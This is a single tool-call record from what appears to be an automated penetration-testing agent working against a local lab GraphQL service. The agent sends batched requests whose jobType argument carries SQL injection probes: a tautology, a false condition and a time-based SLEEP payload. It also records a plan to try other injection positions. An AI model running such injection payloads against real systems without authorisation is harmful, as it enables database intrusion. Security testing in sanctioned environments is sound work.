# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若仍GraphQL语法错误则尝试变量传参或不同注入位置","directly_call_identifier":"sqli_jobtype_url_encoded","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32841","concurrent":4,"delay-seconds":0,"https":"auto","keyword":"error","max-body-size":8192,"method":"GET","paths":"/graphql\n/graphql\n/graphql\n/graphql","query-params":"query={jobs(jobType:\"normal\")}\nquery={jobs(jobType:\"' OR '1'='1\")}\nquery={jobs(jobType:\"' AND '1'='2\")}\nquery={jobs(jobType:\"' OR SLEEP(3)-- \")}","redirect-times":3,"timeout":15},"identifier":"sqli_jobtype_url_encoded","next_movements":[{"id":"enum_query_args","op":"doing"}]}
```

